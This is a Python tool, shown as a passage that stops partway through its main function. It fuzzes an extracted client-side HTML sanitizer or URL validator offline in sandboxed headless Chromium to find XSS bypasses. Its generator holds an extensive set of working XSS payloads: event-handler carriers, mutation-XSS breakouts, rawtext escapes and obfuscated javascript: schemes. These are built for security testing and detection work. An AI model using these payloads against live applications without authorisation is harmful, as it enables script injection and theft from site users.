#!/usr/bin/env python3
"""
enforcer_harness.py - fuzz an extracted client-side sanitizer / URL validator / origin
check OFFLINE, through the sink the application feeds it into.

An agent pulls the enforcer (and whatever it needs) out of a target bundle into a file.
This harness runs it in a headless Chromium with the network disabled, feeds it
candidates, pushes each output through the chosen sink, and reports candidates that
(a) actually executed (a marker call fired) or (b) left an executable node in the live
DOM. It checks the DOM, never the returned string: a substring check proves nothing.

    AN OFFLINE HIT IS A CANDIDATE. Confirm it once, live, through the app's real sink.
    A MISS IS NOT PROOF OF SAFETY. The oracle sees only what this vocabulary generates.

Isolation (this is the approved runner for executing extracted target JS):
  * the code file is copied into a fresh empty temp dir and read from there; Python
    never imports or evals it, and the caller's cwd is never served or navigated;
  * Chromium runs headless in a fresh non-persistent context with offline=True AND a
    route that aborts every request except data:/about:/blob:. Every attempted request
    URL is recorded (an enforcer that phones home is itself interesting);
  * Chromium's sandbox is ON by default. Where the OS refuses it (Ubuntu's AppArmor
    restriction on unprivileged user namespaces), the run stops and asks for an
    explicit --no-sandbox; the network stays off either way.

Usage:
  enforcer_harness.py run --code clean.js --call 'sanitizeQuery(input)' --sink innerHTML --out DIR
  enforcer_harness.py hints --code clean.js
  enforcer_harness.py selftest [--no-sandbox]
"""
from __future__ import annotations

import argparse
import hashlib
import json
import re
import shutil
import sys
import tempfile
from pathlib import Path

MARK = "@@M@@"                      # placeholder in templates
USER_TOKEN = "__HX__"               # placeholder in user candidate files
BATCH = 50
SINKS = ("innerHTML", "outerHTML", "insertAdjacentHTML", "document.write", "srcdoc", "href", "none")

EVENT_HANDLERS = """
onabort onafterprint onanimationcancel onanimationend onanimationiteration onanimationstart
onauxclick onbeforecopy onbeforecut onbeforeinput onbeforematch onbeforepaste onbeforeprint
onbeforetoggle onbeforeunload onbegin onblur oncancel oncanplay oncanplaythrough onchange
onclick onclose oncontentvisibilityautostatechange oncontextlost oncontextmenu
oncontextrestored oncopy oncuechange oncut ondblclick ondrag ondragend ondragenter ondragexit
ondragleave ondragover ondragstart ondrop ondurationchange onemptied onend onended onerror
onfocus onfocusin onfocusout onformdata onfullscreenchange onfullscreenerror
ongotpointercapture onhashchange oninput oninvalid onkeydown onkeypress onkeyup onload
onloadeddata onloadedmetadata onloadstart onlostpointercapture onmessage onmousedown
onmouseenter onmouseleave onmousemove onmouseout onmouseover onmouseup onmousewheel onoffline
ononline onpagehide onpagereveal onpageshow onpageswap onpaste onpause onplay onplaying
onpointercancel onpointerdown onpointerenter onpointerleave onpointermove onpointerout
onpointerover onpointerrawupdate onpointerup onpopstate onprogress onratechange onrepeat
onreset onresize onscroll onscrollend onscrollsnapchange onscrollsnapchanging onsearch
onsecuritypolicyviolation onseeked onseeking onselect onselectionchange onselectstart
onslotchange onstalled onstorage onsubmit onsuspend ontimeupdate ontoggle ontouchcancel
ontouchend ontouchmove ontouchstart ontransitioncancel ontransitionend ontransitionrun
ontransitionstart onunhandledrejection onunload onvolumechange onwaiting onwebkitanimationend
onwebkitanimationiteration onwebkitanimationstart onwebkittransitionend onwheel
""".split()
TAGS = ("script img svg iframe object embed math style body details input video audio source a "
        "form button base meta animate set foreignobject noscript textarea title xmp noembed "
        "template link mglyph mtext").split()
SCHEMES = ("javascript", "vbscript", "data")
GIF = "data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7"

# (family, template, fires_without_interaction)
BASE: list[tuple[str, str, bool]] = [
    ("img-onerror", f"<img src=x onerror={MARK}>", True),
    ("img-onload-data", f'<img src="{GIF}" onload={MARK}>', True),
    ("svg-onload", f"<svg onload={MARK}>", True),
    ("svg-animate-onbegin", f"<svg><animate onbegin={MARK} attributeName=x dur=1s>", True),
    ("svg-set-onbegin", f"<svg><set onbegin={MARK} attributeName=x to=1>", True),
    ("details-ontoggle", f"<details open ontoggle={MARK}>", True),
    ("input-autofocus", f"<input autofocus onfocus={MARK}>", True),
    ("video-onerror", f"<video src=x onerror={MARK}>", True),
    ("audio-onerror", f"<audio src=x onerror={MARK}>", True),
    ("video-source-onerror", f"<video><source onerror={MARK}>", True),
    ("input-image-onerror", f"<input type=image src=x onerror={MARK}>", True),
    ("object-onerror", f"<object data=x onerror={MARK}>", True),
    ("iframe-onload", f"<iframe onload={MARK}></iframe>", True),
    ("iframe-srcdoc", f'<iframe srcdoc="<img src=x onerror={MARK}>"></iframe>', True),
    ("style-onload", f"<style onload={MARK}></style>", True),
    ("body-onload", f"<body onload={MARK}>", True),
    ("animation", f'<style>@keyframes hx{{}}</style><b style="animation-name:hx" onanimationstart={MARK}>', True),
    ("content-visibility", f'<div style="content-visibility:auto" oncontentvisibilityautostatechange={MARK}>', True),
    ("script", f"<script>{MARK}</script>", True),
    ("a-javascript", f'<a href="javascript:{MARK}">x</a>', False),
    ("meta-refresh", f'<meta http-equiv=refresh content="0;url=javascript:{MARK}">', False),
    ("svg-a-xlink", f'<svg><a xlink:href="javascript:{MARK}"><text y=10>x</text></a></svg>', False),
    ("svg-animate-href", f'<svg><a><animate attributeName=href values="javascript:{MARK}"/><text y=10>x</text></a></svg>', False),
    ("form-formaction", f'<form><button formaction="javascript:{MARK}">x</button></form>', False),
    ("embed-javascript", f'<embed src="javascript:{MARK}">', False),
    ("base-javascript", f'<base href="javascript:{MARK}//">', False),
    ("mxss-math-mglyph", f"<math><mtext><table><mglyph><style><img src=x onerror={MARK}>", True),
    ("mxss-svg-p-style", f'<svg></p><style><a id="</style><img src=x onerror={MARK}>">', True),
    ("mxss-form-math", f"<form><math><mtext></form><form><mglyph><style></math><img src=x onerror={MARK}>", True),
    ("mxss-noscript-title", f'<noscript><p title="</noscript><img src=x onerror={MARK}>">', True),
    ("comment-break", f"<!--><img src=x onerror={MARK}>-->", True),
    ("cdata-break", f"<![CDATA[><img src=x onerror={MARK}>]]>", True),
    ("pi-break", f"<?x><img src=x onerror={MARK}>?>", True),
    ("unclosed-tag", f"<img src=x onerror={MARK} ", True),
    ("backtick-template", f"<img src=x onerror=`${{{MARK}}}`>", True),
    ("url-javascript", f"javascript:{MARK}", False),
]
MUTATE = {"img-onerror", "img-onload-data", "svg-onload", "svg-animate-onbegin", "details-ontoggle",
          "iframe-srcdoc", "a-javascript", "url-javascript", "svg-a-xlink"}
SCHEME_VARIANTS = ["JAVASCRIPT:", "JaVaScRiPt:", "java\tscript:", "java\nscript:", "java\rscript:",
                   " javascript:", "\x01javascript:", "javas&#99;ript:", "&#106;avascript:",
                   "javascript&colon;", "jav&#x09;ascript:", "javascript&#58;",
                   "&#x6A;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3A;",
                   "javascript:/*x*/", "vbscript:"]
SEPARATORS = ["/", "\n", "\t", "\f", "/\n"]
RAWTEXT = ["textarea", "title", "style", "noscript", "xmp", "noembed", "iframe", "noframes", "template"]
NAMESPACES = ["<svg>{V}", "<math>{V}", "<svg><foreignObject>{V}", "<math><mi>{V}", "<svg><desc>{V}"]

# Carrier per event so the sweep can actually fire auto events.
def _carrier(ev: str) -> tuple[str, bool]:
    if ev in ("onbegin", "onend", "onrepeat"):
        return f"<svg><animate {ev}={MARK} attributeName=x dur=1ms>", True
    if ev.startswith(("onanimation", "onwebkitanimation")):
        return f'<style>@keyframes hx{{}}</style><b style="animation-name:hx;animation-duration:1ms" {ev}={MARK}>', True
    if ev == "ontoggle":
        return f"<details open {ev}={MARK}>", True
    if ev in ("onfocus", "onfocusin"):
        return f"<input autofocus {ev}={MARK}>", True
    if ev == "oncontentvisibilityautostatechange":
        return f'<div style="content-visibility:auto" {ev}={MARK}>', True
    if ev in ("onload", "onerror"):
        return f"<img src=x {ev}={MARK}>" if ev == "onerror" else f"<svg {ev}={MARK}>", True
    if ev in ("onpageshow", "onpagereveal"):
        return f"<body {ev}={MARK}>", True
    return f"<img src=x {ev}={MARK}>", False


def _case(tpl: str, mode: str) -> str:
    def f(m):
        s = m.group(0)
        if mode == "upper":
            return s.upper()
        return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(s))
    tpl = re.sub(r"(?<=<)/?[a-zA-Z][\w:-]*", f, tpl)
    return re.sub(r"(?<=[\s/])[a-zA-Z][\w:-]*(?==)", f, tpl)


def _ents(s: str, hexa: bool = False) -> str:
    return "".join((f"&#x{ord(c):x};" if hexa else f"&#{ord(c)};") for c in s)


def _tokens(payload: str) -> set[str]:
    low = payload.lower()
    toks = set(re.findall(r"\bon[a-z]+(?==)", low)) | set(re.findall(r"<([a-z][a-z0-9]*)", low))
    toks |= {s for s in SCHEMES if s in low}
    return toks


def generate() -> list[dict]:
    """Deterministic candidate list: (family, template, auto). Marker substituted later."""
    out: list[tuple[str, str, bool]] = list(BASE)
    for fam, tpl, auto in BASE:
        if fam not in MUTATE:
            continue
        out.append((fam + "|case-upper", _case(tpl, "upper"), auto))
        out.append((fam + "|case-mixed", _case(tpl, "mixed"), auto))
        for sep in SEPARATORS:
            out.append((fam + f"|sep-{sep!r}", re.sub(r" (?=on[a-z]+=)", lambda m: sep, tpl), auto))
        for q in ('"', "'"):
            out.append((fam + f"|quote{q}", re.sub(r"(on[a-z]+)=" + re.escape(MARK), lambda m: f"{m.group(1)}={q}{MARK}{q}", tpl), auto))
        m = re.search(r"(on[a-z]+)=" + re.escape(MARK), tpl)
        if m:
            ev = m.group(1)
            out.append((fam + "|split-event", tpl.replace(ev + "=", ev[:2] + ev + ev[2:] + "=", 1), auto))
            out.append((fam + "|null-in-event", tpl.replace(ev + "=", ev[:3] + "\x00" + ev[3:] + "=", 1), auto))
            for name, enc in (("ent-dec", "dec"), ("ent-hex", "hex"), ("ent-double", "double")):
                out.append((fam + "|" + name, tpl.replace(f"{ev}={MARK}", f'{ev}="{{{enc}}}"'), auto))
        tag = re.match(r"<([a-z]+)", tpl)
        if tag:
            t = tag.group(1)
            out.append((fam + "|split-tag", tpl.replace("<" + t, "<" + t[:1] + "<" + t + t[1:], 1), auto))
        if "javascript:" in tpl:
            for v in SCHEME_VARIANTS:
                out.append((fam + f"|scheme-{v!r}", tpl.replace("javascript:", v), auto))
    out.append(("script|split-tag", f"<scr<script>ipt>{MARK}</scr</script>ipt>", True))
    img = f"<img src=x onerror={MARK}>"
    for w in RAWTEXT:
        out.append((f"rawtext-{w}|breakout", f"</{w}>{img}", True))
        out.append((f"rawtext-{w}|title-attr", f'<{w}><p title="</{w}>{img}">', True))
        out.append((f"rawtext-{w}|wrapped", f"<{w}>{img}</{w}>", True))
    for ns in NAMESPACES:
        out.append((f"namespace|{ns.split('{')[0]}", ns.replace("{V}", img), True))
    for ev in EVENT_HANDLERS:
        tpl, auto = _carrier(ev)
        out.append((f"event:{ev}", tpl, auto))
        for mode in ("upper", "mixed"):
            out.append((f"event:{ev}|case-{mode}", _case(tpl, mode), auto))
        for sep in SEPARATORS:
            out.append((f"event:{ev}|sep-{sep!r}", re.sub(r" (?=on[a-z]+=)", lambda m: sep, tpl), auto))
        out.append((f"event:{ev}|quote", tpl.replace(f"{ev}={MARK}", f'{ev}="{MARK}"'), auto))
        out.append((f"event:{ev}|split-event", tpl.replace(ev + "=", ev[:2] + ev + ev[2:] + "=", 1), auto))
        out.append((f"event:{ev}|ent-dec", tpl.replace(f"{ev}={MARK}", f'{ev}="{{dec}}"'), auto))
    wrapped = [b for b in BASE if b[0] in ("img-onerror", "img-onload-data", "svg-animate-onbegin",
                                           "details-ontoggle", "content-visibility")]
    for fam, tpl, auto in wrapped:
        for w in RAWTEXT:
            out.append((f"{fam}|rawtext-{w}-breakout", f"</{w}>{tpl}", auto))
            out.append((f"{fam}|rawtext-{w}-title-attr", f'<{w}><p title="</{w}>{tpl}">', auto))
        for ns in NAMESPACES:
            out.append((f"{fam}|ns-{ns.split('{')[0]}", ns.replace("{V}", tpl), auto))
        for brk in ("<!-->{V}-->", "<![CDATA[>{V}]]>", "<?x>{V}?>", "<!--!>{V}-->", "<a title='{V}'>"):
            out.append((f"{fam}|break-{brk[:6]}", brk.replace("{V}", tpl), auto))
    seen: set[str] = set()
    rows = []
    for fam, tpl, auto in out:
        if tpl in seen:
            continue
        seen.add(tpl)
        rows.append({"family": fam, "template": tpl, "auto": auto})
    return rows


def materialize(tpl: str, cid: int) -> str:
    marker = f"top.__hx({cid})"
    s = tpl.replace("{dec}", _ents(marker)).replace("{hex}", _ents(marker, hexa=True))
    s = s.replace("{double}", _ents(marker).replace("&", "&amp;"))
    return s.replace(MARK, marker)


# ---------------------------------------------------------------- hints

REGEX_LIT = re.compile(r"(?<![\w$)\]])/(?![*/\s])((?:\\.|\[(?:\\.|[^\]\\\n])*\]|[^/\\\n\[])+)/([dgimsuvy]*)")
REGEXP_CTOR = re.compile(r"new\s+RegExp\(\s*(['\"`])((?:\\.|(?!\1).)*)\1")


def hints(code: str) -> dict:
    low = code.lower()
    regexes = []
    for m in REGEX_LIT.finditer(code):
        body = m.group(1)
        if len(body) >= 3 and any(c in body for c in "<>\\[(|^$"):
            regexes.append(f"/{body}/{m.group(2)}")
    regexes += [f"RegExp({m.group(2)!r})" for m in REGEXP_CTOR.finditer(code)]
    return {
        "absent_events": [e for e in EVENT_HANDLERS if e not in low],
        "present_events": [e for e in EVENT_HANDLERS if e in low],
        "absent_tags": [t for t in TAGS if t not in low],
        "absent_schemes": [s for s in SCHEMES if s not in low],
        "regex_literals": list(dict.fromkeys(regexes))[:80],
        "coverage": _coverage(["hint lists are built-in vocabularies; absence of a name in the "
                               "code suggests, not proves, the enforcer ignores it"]),
    }


def _coverage(notes: list[str]) -> dict:
    return {"method": "deterministic_seed_patterns", "exhaustive": False,
            "interpretation": "starting_points_for_agent_review", "notes": notes}


# ---------------------------------------------------------------- browser side

PAGE_JS = r"""
(() => {
  window.__hxFired = new Set();
  window.__hx = (id) => { window.__hxFired.add(id); };
  const URL_ATTRS = new Set(['href','src','action','formaction','xlink:href','background','poster','data','codebase']);
  const BAD = new Set(['javascript:','vbscript:','data:']);
  function proto(v) { try { return new URL(v, document.baseURI).protocol; } catch (e) { return 'invalid'; } }
  function applySink(box, sink, out) {
    const s = String(out);
    if (sink === 'innerHTML') box.innerHTML = s;
    else if (sink === 'insertAdjacentHTML') box.insertAdjacentHTML('beforeend', s);
    else if (sink === 'outerHTML') { const c = document.createElement('span'); box.appendChild(c); c.outerHTML = s; }
    else if (sink === 'document.write') { const f = document.createElement('iframe'); box.appendChild(f);
      const d = f.contentDocument; d.open(); d.write(s); d.close(); }
    else if (sink === 'srcdoc') { const f = document.createElement('iframe'); f.srcdoc = s; box.appendChild(f); }
    else if (sink === 'href') { const a = document.createElement('a'); a.setAttribute('href', s); box.appendChild(a); }
  }
  function scan(root, out, depth) {
    let els; try { els = root.querySelectorAll('*'); } catch (e) { return; }
    for (const el of els) {
      const tag = el.tagName.toLowerCase();
      for (const a of Array.from(el.attributes || [])) {
        const n = a.name.toLowerCase();
        if (n.startsWith('on')) out.structural.push(tag + '[' + n + ']');
        else if (URL_ATTRS.has(n) && BAD.has(proto(a.value))) out.structural.push(tag + '[' + n + '=' + proto(a.value) + ']');
        else if (n === 'srcdoc') out.structural.push(tag + '[srcdoc]');
        else if (n === 'style') out.css.push(tag + '[style]');
      }
      if (tag === 'script') out.structural.push('script');
      else if (tag === 'base') out.structural.push('base');
      else if (tag === 'embed' || tag === 'object') out.structural.push(tag);
      else if (tag === 'meta' && /refresh/i.test(el.getAttribute('http-equiv') || '')) out.structural.push('meta[refresh]');
      else if (tag === 'style') out.css.push('style');
      else if ((tag === 'animate' || tag === 'set') && /href/i.test(el.getAttribute('attributename') || '')) {
        const v = (el.getAttribute('values') || '') + (el.getAttribute('to') || '') + (el.getAttribute('from') || '');
        if (/javascript:/i.test(v.replace(/[\s\x00-\x1f]/g, ''))) out.structural.push(tag + '[href-animation]');
      }
      if ((tag === 'iframe' || tag === 'frame') && depth < 2) {
        try { if (el.contentDocument) scan(el.contentDocument, out, depth + 1); } catch (e) {}
      }
    }
  }
  window.__harness = {
    run(items, sink, expr) {
      const host = document.getElementById('host');
      let fn;
      try { fn = new Function('input', 'return (' + expr + ');'); }
      catch (e) { return items.map(it => ({id: it.id, error: 'call does not compile: ' + e})); }
      const res = [];
      for (const it of items) {
        const box = document.createElement('div'); box.id = 'hx' + it.id; host.appendChild(box);
        const r = {id: it.id, error: null};
        let out;
        try { out = fn(it.payload); } catch (e) { r.error = String((e && e.stack) || e).slice(0, 300); }
        r.output_type = typeof out;
        try { r.output = (typeof out === 'string' ? out : JSON.stringify(out) || String(out)).slice(0, 400); } catch (e) { r.output = '<unserializable>'; }
        if (sink === 'none') { r.accepted = !!out; r.input_proto = proto(it.payload); }
        else if (r.error === null) { try { applySink(box, sink, out); } catch (e) { r.error = 'sink: ' + String(e).slice(0, 200); } }
        res.push(r);
      }
      return res;
    },
    collect(ids, sink) {
      return ids.map(id => {
        const out = {id, fired: window.__hxFired.has(id), structural: [], css: []};
        const box = document.getElementById('hx' + id);
        if (box) {
          scan(box, out, 0);
          if (sink === 'href') { const a = box.querySelector('a');
            if (a && BAD.has(proto(a.getAttribute('href') || ''))) out.structural.push('a[href=' + proto(a.getAttribute('href')) + ']'); }
          box.remove();
        }
        out.structural = Array.from(new Set(out.structural)); out.css = Array.from(new Set(out.css));
        return out;
      });
    },
  };
})();
"""


class SandboxUnavailable(RuntimeError):
    pass


class Runner:
    """One browser, one fresh offline context, one harness page; recreated if a candidate kills it."""

    def __init__(self, code: str, sandbox: bool):
        from playwright.sync_api import sync_playwright
        self.code, self.sandbox = code, sandbox
        self.blocked: list[str] = []
        self._pw = sync_playwright().start()
        try:
            self.browser = self._pw.chromium.launch(headless=True, chromium_sandbox=sandbox,
                                                    args=["--disable-dev-shm-usage"])
        except Exception as exc:
            self._pw.stop()
            if sandbox and "sandbox" in str(exc).lower():
                line = next((l.strip() for l in str(exc).splitlines() if "sandbox" in l.lower()), "sandbox failed")
                raise SandboxUnavailable(line) from exc
            raise
        self.ctx = self.browser.new_context(offline=True, service_workers="block", accept_downloads=False)
        self.ctx.route("**/*", self._route)
        self.page = None
        self.load_errors: list[str] = []
        self._new_page()

    def _route(self, route):
        url = route.request.url
        if url.startswith(("data:", "about:", "blob:")):
            route.continue_()
            return
        self.blocked.append(url[:300])
        route.abort()

    def _new_page(self):
        if self.page is not None:
            try:
                self.page.close()
            except Exception:
                pass
        self.page = self.ctx.new_page()
        errs: list[str] = []
        self.page.on("pageerror", lambda e: errs.append(str(e)[:300]))
        self.page.set_content("<!doctype html><html><head></head><body><div id=host></div></body></html>")
        self.page.add_script_tag(content=PAGE_JS)
        try:
            self.page.add_script_tag(content=self.code)
        except Exception as exc:             # a syntax error in the extract is a user problem, say so
            errs.append("code did not load: " + str(exc)[:300])
        self.page.wait_for_timeout(20)
        for e in errs:                       # later page errors come from candidates, not the extract
            if e not in self.load_errors:
                self.load_errors.append(e)

    def batch(self, items: list[dict], sink: str, expr: str, settle_ms: int) -> list[dict]:
        before = len(self.blocked)
        res = self.page.evaluate("([i,s,e]) => window.__harness.run(i,s,e)", [items, sink, expr])
        self.page.wait_for_timeout(settle_ms)
        col = self.page.evaluate("([ids,s]) => window.__harness.collect(ids,s)", [[i["id"] for i in items], sink])
        if not self.page.url.startswith("about:"):
            raise RuntimeError(f"harness page navigated to {self.page.url[:120]}")
        by = {c["id"]: c for c in col}
        for r in res:
            r.update(by.get(r["id"], {}))
        new = self.blocked[before:]
        for r in res:
            r["blocked_requests"] = new if len(items) == 1 else []
        return res, new

    def close(self):
        try:
            self.browser.close()
        finally:
            self._pw.stop()


def fuzz(code: str, expr: str, sink: str, candidates: list[dict], sandbox: bool, settle_ms: int) -> tuple[list[dict], dict]:
    runner = Runner(code, sandbox)
    rows: list[dict] = []
    try:
        for i in range(0, len(candidates), BATCH):
            chunk = candidates[i:i + BATCH]
            items = [{"id": c["id"], "payload": c["payload"]} for c in chunk]
            try:
                res, new = runner.batch(items, sink, expr, settle_ms)
                if new and len(items) > 1:      # attribute blocked requests by re-running singly
                    raise RuntimeError("requests attempted; re-running batch singly for attribution")
            except Exception as exc:
                res = []
                for it in items:
                    runner._new_page()
                    try:
                        res += runner.batch([it], sink, expr, settle_ms)[0]
                    except Exception as exc2:
                        res.append({"id": it["id"], "error": f"harness: {exc2}"[:300], "fired": False,
                                    "structural": [], "css": [], "blocked_requests": []})
                runner._new_page()
            meta = {c["id"]: c for c in chunk}
            for r in res:
                c = meta[r["id"]]
                rows.append({"id": r["id"], "family": c["family"], "auto": c["auto"], "payload": c["payload"],
                             "output_snippet": r.get("output"), "output_type": r.get("output_type"),
                             "fired": bool(r.get("fired")), "structural": r.get("structural", []),
                             "css": r.get("css", []), "error": r.get("error"),
                             "blocked_requests": r.get("blocked_requests", []),
                             **({"accepted": r.get("accepted"), "input_proto": r.get("input_proto")} if sink == "none" else {})})
        state = {"sandbox": "on" if sandbox else "off", "blocked_requests": list(dict.fromkeys(runner.blocked)),
                 "code_load_errors": runner.load_errors[:20]}
    finally:
        runner.close()
    return rows, state


def rank(rows: list[dict], sink: str) -> list[dict]:
    def score(r):
        if r["fired"]:
            return 0
        if sink == "none" and r.get("accepted") and r.get("input_proto") in ("javascript:", "vbscript:", "data:"):
            return 1
        if r["structural"]:
            return 2
        if r["css"]:
            return 3
        return 9
    return sorted((r for r in rows if score(r) < 9), key=lambda r: (score(r), r["id"]))


def build_candidates(args, code: str) -> tuple[list[dict], int]:
    """The candidates to run, and how many there were before --max."""
    cands: list[dict] = []
    if args.candidates:
        for line in Path(args.candidates).read_text(encoding="utf-8", errors="replace").splitlines():
            if not line.strip():
                continue
            payload = json.loads(line) if line.startswith('"') else line
            cands.append({"family": "user", "template": payload.replace(USER_TOKEN, MARK), "auto": True})
    if not args.no_generate:
        h = hints(code)
        absent = set(h["absent_events"]) | set(h["absent_tags"]) | set(h["absent_schemes"])
        gen = generate()
        gen.sort(key=lambda g: 0 if _tokens(g["template"]) & absent else 1)    # stable: untouched names first
        cands += gen
    available = len(cands)
    cands = cands[: args.max]
    for i, c in enumerate(cands, 1):
        c["id"] = i
        c["payload"] = materialize(c.pop("template"), i)
    return cands, available


def load_code(path: str) -> tuple[str, str]:
    """Copy the extract into a fresh empty dir and read it from there; never from the caller's tree."""
    src = Path(path)
    if not src.is_file():
        sys.exit(f"--code {path}: not a file")
    work = Path(tempfile.mkdtemp(prefix="enforcer-harness-"))
    try:
        dst = work / "enforcer.js"
        shutil.copyfile(src, dst)
        code = dst.read_text(encoding="utf-8", errors="replace")
    finally:
        shutil.rmtree(work, ignore_errors=True)
    return code, hashlib.sha256(code.encode()).hexdigest()


def cmd_run(args) -> int:
    out = Path(args.out)
    if out.exists() and any(out.iterdir()) and not args.force:
        sys.exit(f"--out {out} is not empty (use --force to overwrite)")
    out.mkdir(parents=True, exist_ok=True)
    code, digest = load_code(args.code)
    cands, available = build_candidates(args, code)
    if args.no_sandbox:
        print("WARNING: Chromium sandbox OFF (--no-sandbox). Network is still disabled.", file=sys.stderr)
    try:
        rows, state = fuzz(code, args.call, args.sink, cands, not args.no_sandbox, args.timeout_ms)
    except SandboxUnavailable as exc:
        print(f"Chromium refused to start with its sandbox ({exc}).\nThis OS blocks the sandbox "
              "(on Ubuntu: unprivileged user namespaces are restricted). Re-run with --no-sandbox; "
              "the network stays disabled.", file=sys.stderr)
        return 1
    with (out / "results.jsonl").open("w", encoding="utf-8") as fh:
        for r in rows:
            fh.write(json.dumps(r) + "\n")
    top = rank(rows, args.sink)
    errors = [r["error"] for r in rows if r["error"]]
    tested = len(rows) - len(errors)
    status = ("complete" if tested == available else f"{tested} of {available} candidates tested") if tested else "INVALID RUN"
    summary = {
        "status": status,
        "call": args.call, "sink": args.sink, "code_sha256": digest, "settle_ms": args.timeout_ms,
        "counts": {"candidates": len(rows), "available": available, "fired": sum(r["fired"] for r in rows),
                   "structural": sum(bool(r["structural"]) for r in rows),
                   "css_only": sum(bool(r["css"]) and not r["structural"] and not r["fired"] for r in rows),
                   "errors": len(errors), "first_error": errors[0] if errors else None,
                   **({"accepted": sum(bool(r.get("accepted")) for r in rows)} if args.sink == "none" else {})},
        "top_hits": [{k: r[k] for k in ("id", "family", "payload", "fired", "structural", "css", "output_snippet")}
                     for r in top[:50]],
        "sandbox": state["sandbox"], "network_blocked_count": len(state["blocked_requests"]),
        "blocked_requests": state["blocked_requests"][:50], "code_load_errors": state["code_load_errors"],
        "coverage": _coverage(["string/DOM oracle; a miss is not proof of safety",
                               "interaction-required events reported structurally only",
                               "client copy only: the server or another view may sanitize differently",
                               "an offline hit is a candidate; confirm once live through the app's real sink"]),
    }
    (out / "summary.json").write_text(json.dumps(summary, indent=2), encoding="utf-8")
    c = summary["counts"]
    if not tested:
        print(f"INVALID RUN: none of {len(rows)} candidates got through --call {args.call!r}, so nothing was tested. "
              f"First error: {errors[0] if errors else 'there were no candidates'}")
        for line in state["code_load_errors"][:3]:
            print(f"  code load error: {line}")
        print(f"results: {out / 'results.jsonl'}")
        return 1
    if status != "complete":
        print(f"{status}: {available - len(rows)} cut by --max, {len(errors)} errored"
              + (f" (first: {errors[0]})" if errors else ""))
    print(f"{c['candidates']} candidates | fired {c['fired']} | structural {c['structural']} | "
          f"errors {c['errors']} | blocked requests {summary['network_blocked_count']} | sandbox {state['sandbox']}")
    if state["code_load_errors"]:
        print("code load errors (check the extract):", *state["code_load_errors"][:3], sep="\n  ")
    for r in top[:10]:
        why = "FIRED" if r["fired"] else ("accepted" if r.get("accepted") else ",".join(r["structural"] or r["css"]))
        print(f"  #{r['id']:<5} {why:<28} {r['family']:<34} {r['payload'][:90]!r}")
    print(f"results: {out / 'results.jsonl'}\nAn offline hit is a candidate: confirm once live through the app's real sink.")
    return 0 if status == "complete" else 3


def cmd_hints(args) -> int:
    code, _ = load_code(args.code)
    h = hints(code)
    print(json.dumps(h, indent=2))
    print(f"# {len(h['absent_events'])}/{len(EVENT_HANDLERS)} event handlers never mentioned; "
          f"present: {', '.join(h['present_events'][:15]) or 'none'}", file=sys.stderr)
    print(f"# tags never mentioned: {', '.join(h['absent_tags'])}", file=sys.stderr)
    print(f"# schemes never mentioned: {', '.join(h['absent_schemes']) or 'none'}", file=sys.stderr)
    print(f"# {len(h['regex_literals'])} regex literals found - read these next", file=sys.stderr)
    return 0


SELFTEST_NAIVE = r"""function clean(s){ s = s.replace(/<script.*?>/gi, '');
  return s.replace(/on(error|load|click|mouseover)\s*=/gi, ''); }"""
SELFTEST_STRICT = r"""function clean(s){ return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;')
  .replace(/>/g,'&gt;').replace(/"/g,'&quot;').replace(/'/g,'&#39;'); }"""
SELFTEST_NET = r"""try { fetch('http://example.com/'); } catch (e) {}
function clean(s){ new Image().src = 'http://example.com/x'; try { fetch('http://example.com/y'); } catch (e) {} return s; }"""


def _selftest_cands(n: int) -> list[dict]:
    gen = generate()[:n]
    for i, c in enumerate(gen, 1):
        c["id"] = i
        c["payload"] = materialize(c.pop("template"), i)
    return gen


def cmd_selftest(args) -> int:
    ok = True
    sandbox = not args.no_sandbox
    try:
        rows, _ = fuzz(SELFTEST_NAIVE, "clean(input)", "innerHTML", _selftest_cands(400), sandbox, 150)
    except SandboxUnavailable as exc:
        print(f"FAIL sandbox: Chromium refused its sandbox ({exc}); re-run: selftest --no-sandbox")
        return 1
    fired = [r for r in rows if r["fired"]]
    print(f"{'PASS' if fired else 'FAIL'} naive enforcer: {len(fired)} candidates fired "
          f"(e.g. {fired[0]['family'] if fired else '-'})")
    ok &= bool(fired)
    rows, _ = fuzz(SELFTEST_STRICT, "clean(input)", "innerHTML", _selftest_cands(400), sandbox, 150)
    bad = [r for r in rows if r["fired"] or r["structural"]]
    print(f"{'PASS' if not bad else 'FAIL'} strict escaper: {len(bad)} fired/structural (want 0)")
    ok &= not bad
    rows, state = fuzz(SELFTEST_NET, "clean(input)", "innerHTML", _selftest_cands(3), sandbox, 150)
    blocked = state["blocked_requests"]
    want = {"http://example.com/", "http://example.com/x", "http://example.com/y"}
    good = want <= set(blocked)
    print(f"{'PASS' if good else 'FAIL'} network: {len(blocked)} requests attempted, all aborted "
          f"before leaving the browser ({', '.join(sorted(set(blocked)))})")
    ok &= good
    print(f"sandbox: {'on' if sandbox else 'off'}")
    return 0 if ok else 1


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="Fuzz an extracted client-side enforcer offline through a sink.")
    sub = ap.add_subparsers(dest="cmd", required=True)
    r = sub.add_parser("run", help="fuzz the enforcer and write results.jsonl + summary.json")
    r.add_argument("--code", required=True, help="file holding the extracted enforcer JS (copied, never run in place)")
    r.add_argument("--call", required=True, help="JS expression using `input`, e.g. 'sanitizeQuery(input)'")
    r.add_argument("--sink", choices=SINKS, default="innerHTML", help="where the app puts the output (default innerHTML)")
    r.add_argument("--candidates", help="extra candidates, one per line (JSON string lines allowed); __HX__ = marker call")
    r.add_argument("--no-generate", action="store_true", help="only run --candidates")
    r.add_argument("--max", type=int, default=None, help="stop after this many candidates (default: all of them)")
    r.add_argument("--timeout-ms", type=int, default=150, help="settle time per batch for async events (default 150)")
    r.add_argument("--no-sandbox", action="store_true", help="run Chromium without its sandbox (network stays off)")
    r.add_argument("--out", required=True, help="output directory (must be empty unless --force)")
    r.add_argument("--force", action="store_true", help="allow a non-empty --out")
    h = sub.add_parser("hints", help="names/schemes the code never mentions + its regex literals")
    h.add_argument("--code", required=True)
    s = sub.add_parser("selftest", help="prove the oracle fires, stays quiet on a strict escaper, and blocks network")
    s.add_argument("--no-sandbox", action="store_true")
    args = ap.parse_args(argv)
    try:
        import playwright  # noqa: F401
    except ImportError:
        if args.cmd != "hints":
